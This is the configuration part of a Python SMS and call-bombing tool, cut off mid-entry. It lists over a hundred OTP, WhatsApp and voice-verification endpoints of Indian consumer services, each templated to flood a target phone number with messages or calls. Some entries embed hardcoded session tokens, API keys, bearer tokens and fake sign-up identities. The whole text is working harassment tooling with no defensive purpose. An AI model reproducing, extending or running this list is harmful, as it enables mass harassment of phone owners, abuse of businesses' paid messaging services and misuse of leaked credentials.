import asyncio
import aiohttp
import time
import os
from colorama import init, Fore, Style
import sys

init(autoreset=True)
running = True

API_CONFIGS = [
    # ==========================================
    # PART 1: APIs FROM testing.py (High Quality Headers) - 35 APIs
    # ==========================================
    {"url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "method": "POST", "headers": {"Content-Type": "application/json", "X-Session-Token": "7836451c-4b02-4a00-bde1-15f7fb50312a"}, "data": lambda phone: f'{{"captcha":null,"phoneCode":"+91","telephone":"{phone}"}}'},
    {"url": "https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda phone: f"check_mobile_number=1&contact={phone}"},
    {"url": "https://www.shemaroome.com/users/resend_otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda phone: f"mobile_no=%2B91{phone}"},
    {"url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB&version=1.0.0", "method": "POST", "headers": {"content-type": "application/json", "x-app-id": "d7547338-c70e-4130-82e3-1af74eda6797"}, "data": lambda phone: f'{{"phone_number":{{"number":"{phone}","country_code":"+91"}}}}'},
    {"url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6", "method": "POST", "headers": {"x-app-id": "66ef3594-1e51-4e15-87c5-05fc8208a20f", "content-type": "application/json; charset=UTF-8"}, "data": lambda phone: f'{{"notification_channel":"WHATSAPP","phone_number":{{"country_code":"+91","number":"{phone}"}}}}'},
    {"url": "https://api.bikefixup.com/api/v2/send-registration-otp", "method": "POST", "headers": {"content-type": "application/json; charset=UTF-8"}, "data": lambda phone: f'{{"phone":"{phone}","app_signature":"4pFtQJwcz6y"}}'},
    {"url": "https://services.rappi.com/api/rappi-authentication/login/whatsapp/create", "method": "POST", "headers": {"Content-Type": "application/json; charset=UTF-8"}, "data": lambda phone: f'{{"phone":"{phone}","country_code":"+91"}}'},
    {"url": "https://stratzy.in/api/web/auth/sendPhoneOTP", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://stratzy.in"}, "data": lambda phone: f'{{"phoneNo":"{phone}"}}'},
    {"url": "https://stratzy.in/api/web/whatsapp/sendOTP", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://stratzy.in"}, "data": lambda phone: f'{{"phoneNo":"{phone}"}}'},
    {"url": "https://wellacademy.in/store/api/numberLoginV2", "method": "POST", "headers": {"content-type": "application/json; charset=UTF-8"}, "data": lambda phone: f'{{"contact_no":"{phone}"}}'},
    {"url": "https://communication.api.hungama.com/v1/communication/otp", "method": "POST", "headers": {"Content-Type": "application/json", "identifier": "home"}, "data": lambda phone: f'{{"mobileNo":"{phone}","countryCode":"+91","appCode":"un","messageId":"1"}}'},
    {"url": "https://api.servetel.in/v1/auth/otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=utf-8"}, "data": lambda phone: f"mobile_number={phone}"},
    {"url": "https://merucabapp.com/api/otp/generate", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda phone: f"mobile_number={phone}"},
    {"url": "https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp", "method": "POST", "headers": {"Content-Type": "application/json", "origin": "https://www.beepkart.com"}, "data": lambda phone: f'{{"city":362,"fullName":"","phone":"{phone}","source":"myaccount"}}'},
    {"url": "https://lendingplate.com/api.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda phone: f"mobiles={phone}&resend=Resend&clickcount=3"},
    {"url": "https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2", "method": "POST", "headers": {"Content-Type": "application/json", "client-id": "snitch_secret"}, "data": lambda phone: f'{{"mobile_number":"+91{phone}"}}'},
    {"url": "https://ekyc.daycoindia.com/api/nscript_functions.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda phone: f"api=send_otp&brand=dayco&mob={phone}&resend_otp=resend_otp"},
    {"url": "https://api.penpencil.co/v1/users/resend-otp?smsType=1", "method": "POST", "headers": {"content-type": "application/json; charset=utf-8"}, "data": lambda phone: f'{{"organizationId":"5eb393ee95fab7468a79d189","mobile":"{phone}"}}'},
    {"url": "https://user-auth.otpless.app/v2/lp/user/transaction/intent/e51c5ec2-6582-4ad8-aef5-dde7ea54f6a3", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobile":"{phone}","selectedCountryCode":"+91"}}'},
    {"url": "https://www.myimaginestore.com/mobilelogin/index/registrationotpsend/", "method": "POST", "headers": {"content-type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda phone: f"mobile={phone}"},
    {"url": "https://www.nobroker.in/api/v3/account/otp/send", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda phone: f"phone={phone}&countryCode=IN"},
    {"url": "https://www.cossouq.com/mobilelogin/otp/send", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda phone: f"mobilenumber={phone}&otptype=register"},
    {"url": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobileNumber":"{phone}"}}'},
    {"url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send", "method": "POST", "headers": {"Content-Type": "application/json", "gk-request-id": "a0cecd38-e690-48d5-ab80-b9d2feed3761"}, "data": lambda phone: f'{{"phone":"{phone}","country":"in"}}'},
    {"url": lambda phone: f"https://www.jockey.in/apps/jotp/api/login/send-otp/+91{phone}?whatsapp=false", "method": "GET", "headers": {"Host": "www.jockey.in"}, "data": None},
    {"url": lambda phone: f"https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{phone}?whatsapp=true", "method": "GET", "headers": {"Host": "www.jockey.in"}, "data": None},
    {"url": "https://prodapi.newme.asia/web/otp/request", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobile_number":"{phone}","resend_otp_request":true}}'},
    {"url": lambda phone: f"https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={phone}", "method": "GET", "headers": {}, "data": None},
    {"url": "https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create", "method": "POST", "headers": {"Content-Type": "application/json; charset=utf-8"}, "data": lambda phone: f'{{"country_code":"+91","phone":"{phone}"}}'},
    {"url": "https://www.foxy.in/api/v2/users/send_otp", "method": "POST", "headers": {"Content-Type": "application/json", "Origin": "https://www.foxy.in"}, "data": lambda phone: f'{{"guest_token":"01943c60-aea9-7ddc-b105-e05fbcf832be","user":{{"phone_number":"+91{phone}"}},"device":null,"invite_code":""}}'},
    {"url": "https://auth.eka.care/auth/init", "method": "POST", "headers": {"Content-Type": "application/json; charset=UTF-8"}, "data": lambda phone: f'{{"payload":{{"allowWhatsapp":true,"mobile":"+91{phone}"}},"type":"mobile"}}'},
    {"url": "https://www.foxy.in/api/v2/users/send_otp", "method": "POST", "headers": {"Content-Type": "application/json", "Accept": "application/json"}, "data": lambda phone: f'{{"user":{{"phone_number":"+91{phone}"}},"via":"whatsapp"}}'},
    {"url": "https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode", "method": "POST", "headers": {"Content-Type": "application/json", "Origin": "https://smytten.com"}, "data": lambda phone: f'{{"ad_id":"","device_info":{{}},"device_id":"","app_version":"","device_token":"","device_platform":"web","phone":"{phone}","email":"test@example.com"}}'},
    {"url": "https://api.wakefit.co/api/consumer-sms-otp/", "method": "POST", "headers": {"Content-Type": "application/json", "API-Secret-Key": "ycq55IbIjkLb", "API-Token": "c84d563b77441d784dce71323f69eb42"}, "data": lambda phone: f'{{"mobile":"{phone}","whatsapp_opt_in":1}}'},
    {"url": "https://www.caratlane.com/cg/dhevudu", "method": "POST", "headers": {"Content-Type": "application/json", "Authorization": "b945ebaf43ed7541d49cfd60bd82b81908edff8d465caecfe58deef209"}, "data": lambda phone: f'{{"query":"mutation {{SendOtp(input: {{mobile: \\"{phone}\\",isdCode: \\"91\\",otpType: \\"registerOtp\\"}}) {{status {{message code}}}}}}"}}'},
    {"url": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}","isOtpViaCallAtLogin":"true"}}'},
    {"url": "https://www.1mg.com/auth_api/v6/create_token", "method": "POST", "headers": {"Content-Type": "application/json; charset=utf-8"}, "data": lambda phone: f'{{"number":"{phone}","otp_on_call":true}}'},
    {"url": "https://profile.swiggy.com/api/v3/app/request_call_verification", "method": "POST", "headers": {"Content-Type": "application/json; charset=utf-8"}, "data": lambda phone: f'{{"mobile":"{phone}"}}'},
    {"url": "https://www.myimaginestore.com/mobilelogin/index/registrationotpsend/", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda phone: f"mobile={phone}"},
    {"url": "https://www.flipkart.com/api/6/user/voice-otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobile":"{phone}"}}'},
    {"url": "https://www.amazon.in/ap/signin", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda phone: f"phone={phone}&action=voice_otp"},
    {"url": "https://accounts.paytm.com/signin/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}"}}'},
    {"url": "https://www.zomato.com/php/o2_api_handler.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda phone: f"phone={phone}&type=voice"},
    {"url": "https://www.makemytrip.com/api/4/voice-otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}"}}'},
    {"url": "https://www.goibibo.com/user/voice-otp/generate/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}"}}'},
    {"url": "https://api.olacabs.com/v1/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}"}}'},
    {"url": "https://auth.uber.com/v2/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}"}}'},
    {"url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6", "method": "POST", "headers": {"x-app-id": "66ef3594-1e51-4e15-87c5-05fc8208a20f", "content-type": "application/json; charset=UTF-8"}, "data": lambda phone: f'{{"notification_channel":"WHATSAPP","phone_number":{{"country_code":"+91","number":"{phone}"}}}}'},
    {"url": "https://www.foxy.in/api/v2/users/send_otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"user":{{"phone_number":"+91{phone}"}},"via":"whatsapp"}}'},
    {"url": "https://stratzy.in/api/web/whatsapp/sendOTP", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phoneNo":"{phone}"}}'},
    {"url": lambda phone: f"https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{phone}?whatsapp=true", "method": "GET", "headers": {}, "data": None},
    {"url": "https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create", "method": "POST", "headers": {"Content-Type": "application/json; charset=utf-8"}, "data": lambda phone: f'{{"country_code":"+91","phone":"{phone}"}}'},
    {"url": "https://auth.eka.care/auth/init", "method": "POST", "headers": {"Content-Type": "application/json; charset=UTF-8"}, "data": lambda phone: f'{{"payload":{{"allowWhatsapp":true,"mobile":"+91{phone}"}},"type":"mobile"}}'},
    {"url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phoneCode":"+91","telephone":"{phone}"}}'},
    {"url": "https://www.nobroker.in/api/v3/account/otp/send", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda phone: f"phone={phone}&countryCode=IN"},
    {"url": "https://pharmeasy.in/api/v2/auth/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}"}}'},
    {"url": "https://api.wakefit.co/api/consumer-sms-otp/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobile":"{phone}"}}'},
    {"url": "https://api.byjus.com/v2/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}"}}'},
    {"url": "https://communication.api.hungama.com/v1/communication/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobileNo":"{phone}","countryCode":"+91","appCode":"un","messageId":"1","device":"web"}}'},
    {"url": "https://merucabapp.com/api/otp/generate", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda phone: f"mobile_number={phone}"},
    {"url": "https://api.doubtnut.com/v4/student/login", "method": "POST", "headers": {"content-type": "application/json; charset=utf-8"}, "data": lambda phone: f'{{"phone_number":"{phone}","language":"en"}}'},
    {"url": "https://api.penpencil.co/v1/users/resend-otp?smsType=1", "method": "POST", "headers": {"content-type": "application/json; charset=utf-8"}, "data": lambda phone: f'{{"organizationId":"5eb393ee95fab7468a79d189","mobile":"{phone}"}}'},
    {"url": "https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobile_number":"+91{phone}"}}'},
    {"url": "https://ekyc.daycoindia.com/api/nscript_functions.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda phone: f"api=send_otp&brand=dayco&mob={phone}&resend_otp=resend_otp"},
    {"url": "https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}","city":362}}'},
    {"url": "https://lendingplate.com/api.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda phone: f"mobiles={phone}&resend=Resend"},
    {"url": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobileNumber":"{phone}"}}'},
    {"url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}","country":"in"}}'},
    {"url": "https://prodapi.newme.asia/web/otp/request", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobile_number":"{phone}","resend_otp_request":true}}'},
    {"url": lambda phone: f"https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={phone}", "method": "GET", "headers": {}, "data": None},
    {"url": "https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}","email":"test@example.com"}}'},
    {"url": "https://www.caratlane.com/cg/dhevudu", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"query":"mutation {{SendOtp(input: {{mobile: \\"{phone}\\",isdCode: \\"91\\",otpType: \\"registerOtp\\"}}) {{status {{message code}}}}}}"}}'},
    {"url": "https://api.bikefixup.com/api/v2/send-registration-otp", "method": "POST", "headers": {"Content-Type": "application/json; charset=UTF-8"}, "data": lambda phone: f'{{"phone":"{phone}","app_signature":"4pFtQJwcz6y"}}'},
    {"url": "https://wellacademy.in/store/api/numberLoginV2", "method": "POST", "headers": {"Content-Type": "application/json; charset=UTF-8"}, "data": lambda phone: f'{{"contact_no":"{phone}"}}'},
    {"url": "https://api.servetel.in/v1/auth/otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=utf-8"}, "data": lambda phone: f"mobile_number={phone}"},
    {"url": "https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda phone: f"check_mobile_number=1&contact={phone}"},
    {"url": "https://www.shemaroome.com/users/resend_otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda phone: f"mobile_no=%2B91{phone}"},
    {"url": "https://www.cossouq.com/mobilelogin/otp/send", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda phone: f"mobilenumber={phone}&otptype=register"},
    {"url": "https://www.myimaginestore.com/mobilelogin/index/registrationotpsend/", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda phone: f"mobile={phone}"},
    {"url": "https://user-auth.otpless.app/v2/lp/user/transaction/intent/e51c5ec2-6582-4ad8-aef5-dde7ea54f6a3", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"mobile":"{phone}","selectedCountryCode":"+91"}}'},
    {"url": "https://prod-api.hoichoi.dev/core/api/v1/auth/signinup/code", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.hoichoi.tv"}, "data": lambda phone: f'{{"phoneNumber":"+91{phone}"}}'},
    {"url": "https://www.shemaroome.com/users/mobile_no_signup", "method": "POST", "headers": {"content-type": "application/x-www-form-urlencoded; charset=UTF-8", "origin": "https://www.shemaroome.com"}, "data": lambda phone: f"mobile_no=+91{phone}&registration_source=organic"},
    {"url": "https://www.hathway.com/api/sendOtp", "method": "POST", "headers": {"content-type": "application/x-www-form-urlencoded; charset=UTF-8", "origin": "https://www.hathway.com"}, "data": lambda phone: f"c_contact={phone}"},
    {"url": "https://www.licious.in/api/login/signup", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.licious.in"}, "data": lambda phone: f'{{"phone":"{phone}","captcha_token":""}}'},
    {"url": "https://accounts.box8.co.in/customers/sign_up", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://box8.in", "authorization": "Bearer eyJraWQiOiIxZWQ1ZDFiNjI5NDY0MmFlOWEyZGU2NDQzZWZlZmI2Y2I8OTRkMjAwNjU0NGUzYzljOWE3N2JkM2UwYzkyNThhIiwiYWxnIjoiUlMyNTYifQ.eyJpYXQiOjE3NTcwODU4MjcsImV4cCI6MTc1NzIwNTAwMCwic3NpZCI6IjRiNzg3NWMxLTE4MzctNDg3MS05MmI4LTFmN2RmMDc5NzUzYzE3NTcwODU4MjciLCJhY2Nfd3lwZSI6IkFub255bW91c0FjY291bnQiLCJwbGF0Zm9ybSI6IndlYiIsImRldmljZV9pZCI6ImFqdHU2ZnhhLWhhY2stOXQ4ei14enB2LXBoeXA0czdzZTd1OSIsImJyYW5kX2lkIjoxLCJhdWQiOiJjdXN0b21lciIsImlzcyI6ImFjY291bnRzLmJveDguY28uaW4ifQ.Zycdly8bvjNtJGk2UKH-vxcMc8JS11pNhGV9mJff0BgN7lkSgBqWds95-dsrvlQ3fBw3Fzf0nwojxbqra1OBK9ATL5g8f3AI2iEZk0bhI2wNivt1tJ8hLMxWu3wK5TTHtDsoj6MYh85pVXgH00TNYMARUyOQFNuqeMBLpWIqASBe-6CJlSosTqvcu1XMvBr7Ie1nPBL4ZDR3ZIbLAp6HQ-PVxKKrhdEn_lzOk0NqCow2SZZbG7BSn8E16nDTW6YvEi2-HFYdbWgcY-vDiQUhl-nves4RRz9LiAvr6X3ZYed7CteGa4X4LSGlmf5jl1KHM7NwEeoZwbYDVVIaFQc5xPNVKCFvdFhU9rDfO-G_ytz8lbqA3qMnLp56Vcp38eACzKAKVN3my946kGOQiOV80lxuswUIb32ZXAG6GiKbT-REau76CGHwm0wjqWRmNVNhedUPWAo-Mv86-PB4yLVksedNJK5Q5Sgm0VVra_TWNcZkwKqtYIzSM15pLTbOgEeUkRRBQjmyyLw7o_j8BjdYTSo5RjyeTbYG9AjzLz7dfJPVybwuel5cLggtnET4jWzPlm42fJj3aeqcjhsdKMKS3yhvV65zrzGYLsMc4xqsGIW1b2ZBPcFC1z6zWG1tX0ENOQnR2E_gAG6OThbkhIeRf5Y58yBgfFFSZTbT4hfrqwM"}, "data": lambda phone: f'{{"phone_no":"{phone}","name":"Karatos","email":"lustion@gmail.com","password":"karatospy@"}}'},
    {"url": "https://api.lazypay.in/api/lazypay/v0/userportal/sendOtp", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://lazypay.in"}, "data": lambda phone: f'{{"username":"{phone}"}}'},
    {"url": "https://api.kreditbee.in/v1/me/otp", "method": "PUT", "headers": {"content-type": "application/json", "authority": "api.kreditbee.in", "origin": "https://pwa-web1.kreditbee.in"}, "data": lambda phone: f'{{"reason":"loginOrRegister","mobile":"{phone}","appsflyerId":"650acda6-5926-435b-bb5c-e7114b6ac279-p"}}'},
    {"url": "https://api.gopaysense.com/users/otp", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.gopaysense.com"}, "data": lambda phone: f'{{"phone":"{phone}"}}'},
    {"url": "https://auth.zee5.com/v1/user/sendotp", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.zee5.com"}, "data": lambda phone: f'{{"phoneno":"91{phone}"}}'},
    {"url": "https://production.apna.co/api/userprofile/v1/otp/", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://employer.apna.co"}, "data": lambda phone: f'{{"phone_number":"91{phone}","retries":0,"hash_type":"employer","source":"employer"}}'},
    {"url": "https://userservice.goibibo.com/ext/web/pwa/send/token/OTP_IS_REG", "method": "POST", "headers": {"content-type": "application/json", "authorization": "h4nhc9jcgpAGIjp", "origin": "https://www.goibibo.com"}, "data": lambda phone: f'{{"loginId":"{phone}","countryCode":91,"channel":["MOBILE"],"type":6,"appHashKey":"@www.goibibo.com #"}}'},
    {"url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.lenskart.com", "X-Session-Token": "542cdf49-0851-40fb-af7f-c921e3e261d4"}, "data": lambda phone: f'{{"captcha":null,"phoneCode":"+91","telephone":"{phone}"}}'},
    {"url": "https://www.foodstories.shop/shop/", "method": "POST", "headers": {"content-type": "text/plain;charset=UTF-8", "origin": "https://www.foodstories.shop"}, "data": lambda phone: f'[{{"mobilenumber":"{phone}"}}]'},
    {"url": "https://pvt-product.cars24.com/pp/auth/mobile/otp/send/", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.cars24.com", "x-api-key": "qGuMZcWGxZpgd8uSH4rgkal4v1evAlCd"}, "data": lambda phone: f'{{"mobile":"{phone}"}}'},
    {"url": "https://anthe.aakash.ac.in/anthe/global-otp-verify", "method": "POST", "headers": {"content-type": "application/x-www-form-urlencoded; charset=UTF-8", "origin": "https://anthe.aakash.ac.in"}, "data": lambda phone: f"mobileparam={phone}&global_data_id=anthe-otp-verify&student_name=&corpid="},
    {"url": "https://sotp-api.lucentinnovation.com/v6/otp", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://eatanytime.in", "shop_name": "eat-anytime.myshopify.com"}, "data": lambda phone: f'{{"username":"{phone}","type":"mobile","domain":"eatanytime.in"}}'},
    {"url": "https://apigateway.pantaloons.com/common/sendOTP", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.pantaloons.com", "authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ0b2tlblBheWxvYWQiOnsiZGV2aWNlSWQiOiJlYTFkZDQ3YS00ZGI5LTRhZmMtYTlmZC1mODJhMzA2Y2Q4ZmIifSwiaWF0IjoxNzU3MDEyNjkzfQ.OKeRLCKBP3jAka6N_YOqi5rK2N8s7EzcHpKLycI-tNU"}, "data": lambda phone: f'{{"brand":"pantaloons","validateHash":false,"utmSource":"-1","version":3.4,"geoLocation":{{"latitude":343}},"deviceType":"mobile","fcmToken":"111","mobile":"{phone}","mode":"verify","cartId":0,"customerId":0,"sliderSource":"-1","cartOperation":"add","deviceId":"ea1dd47a-4db9-4afc-a9fd-f82a306cd8fb","deviceToken":"cef5f364dcdce7fb722187800f0466ee.1757012693","sessionId":"cef5f364dcdce7fb722187800f0466ee","hash":"c9e5eafc4163f586b6ecbdabe7d9a284"}}'},
    {"url": "https://m.snapdeal.com/signupCompleteAjax", "method": "POST", "headers": {"content-type": "application/json;charset=UTF-8", "origin": "https://m.snapdeal.com"}, "data": lambda phone: f'{{"j_password":null,"j_mobilenumber":"{phone}","agree":true,"j_confpassword":null,"journey":"mobile","numberEdit":false,"j_fullname":"Guest","swp":true}}'},
    {"url": "https://api.penpencil.co/v1/users/register/5eb393ee95fab7468a79d189?smsType=0", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.pw.live", "randomid": "494dfb28-1e43-4aa2-bc78-ecc1f99aa1a5"}, "data": lambda phone: f'{{"mobile":"{phone}","countryCode":"+91","subOrgId":"SUB-PWLI000"}}'},
    {"url": "https://api.account.relianceretail.com/service/application/retail-auth/v2.0/send-otp", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://account.relianceretail.com", "authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyZXR1cm5fdWlfdXJsIjoid3d3Lmppb21hcnQuY29tL2N1c3RvbWVyL2FjY291bnQvbG9naW4_bXNpdGU9eWVzIiwiY2xpZW50X2lkIjoiZmRiNjQ2ZWEtZTcwOC00NzI5LWE5NTMtMjI4ZmExY2I4MzU1IiwiaWF0IjoxNzU3MDQzMjE4LCJzYWx0IjowfQ.f2c844dH_df5Hf0y1mIXipqTX8BMgUzbNDe-sV7jEdI"}, "data": lambda phone: f'{{"mobile":"{phone}"}}'},
    {"url": "https://www.shopsy.in/2.rome/api/1/action/view", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.shopsy.in", "x-user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36 FKUA/msite/0.0.4/msite/Mobile"}, "data": lambda phone: f'{{"actionRequestContext":{{"loginIdPrefix":"+91","loginId":"{phone}","clientQueryParamMap":{{"ret":"/","entryPage":"HEADER_ACCOUNT"}},"loginType":"MOBILE","verificationType":"OTP","screenName":"LOGIN_V4_MOBILE","sourceContext":"DEFAULT","type":"LOGIN_IDENTITY_VERIFY"}}}}'},
    {"url": "https://profile.swiggy.com/api/v3/app/request_call_verification", "method": "POST", "headers": {"Content-Type": "application/json; charset=utf-8"}, "data": lambda phone: f'{{"mobile":"{phone}"}}'},
    {"url": "https://www.proptiger.com/madrox/app/v2/entity/login-with-number-on-call", "method": "POST", "headers": {"Content-Type": "application/json; charset=utf-8"}, "data": lambda phone: f'{{"contactNumber":"{phone}","domainId":"2"}}'},
    {"url": "https://www.olx.in/api/auth/authenticate?lang=en-IN", "method": "POST", "headers": {"content-type": "application/json", "Origin": "https://www.olx.in"}, "data": lambda phone: f'{{"grantType":"retry","method":"call","phone":"+91{phone}","language":"en-IN"}}'},
    {"url": "https://www.swiggy.com/dapi/auth/signup", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.swiggy.com"}, "data": lambda phone: f'{{"mobile":"{phone}","name":"Robert Hofman","email":"5n06uwcbog@jkotypc.com","referral":"","otp":"","_csrf":""}}'},
    {"url": "https://www.swiggy.com/dapi/auth/sms-otp", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.swiggy.com"}, "data": lambda phone: f'{{"mobile":"{phone}","_csrf":""}}'},
    {"url": "https://walletapi.mobikwik.com/walletapis/redirectflow/otpgenrate/resendotp?epayVersion=v1", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://e-pay.mobikwik.com", "x-mclient": "27"}, "data": lambda phone: f'{{"id":"MNRF-68d57d9ce4b0126bac8bc8ba","cell":"{phone}","otpSource":1}}'},
    {"url": "https://accounts.zomato.com/login/phone", "method": "POST", "headers": {"User-Agent": "Mozilla/5.0"}, "data": lambda phone: f"csrf_token=CSRF_HERE&number={phone}"},
    {"url": "https://www.urbanclap.com/api/v2/growth/web/initiateLogin", "method": "POST", "headers": {"content-type": "application/json", "origin": "https://www.urbancompany.com", "x-brand-key": "urbanCompany"}, "data": lambda phone: 